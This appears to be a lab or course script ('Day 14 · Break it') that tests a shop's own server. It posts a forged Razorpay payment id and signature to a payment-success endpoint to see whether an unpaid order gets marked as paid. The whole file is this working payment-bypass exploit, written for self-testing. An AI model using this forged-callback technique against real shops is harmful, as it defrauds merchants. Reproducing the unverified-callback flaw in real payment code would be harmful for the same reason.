// Day 14 · Break it: skip paying and just tell the server "it worked", the way the browser does.
// Usage: npm run attack:day14-fake-browser-success
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";
import { pendingOrder } from "../checks/lib/shop";
import { orderStatus } from "../checks/lib/payments";

async function main() {
  start("Day 14 · Fake success from the browser");
  const buyer = await loginAs("checker");
  const order = await pendingOrder(buyer, 3);
  const reply = await request("/api/payments/success", {
    method: "POST",
    body: { orderId: order.id, razorpay_order_id: order.razorpayOrderId, razorpay_payment_id: "pay_iwishipaid", razorpay_signature: "trust-me" },
    session: buyer,
  });
  console.log(`POST /api/payments/success with a made-up payment → ${reply.status}`);
  console.log(`Order #${order.id} is now: ${(await orderStatus(order.id)).status} (no money was taken)`);
  process.exit(0);
}

main();
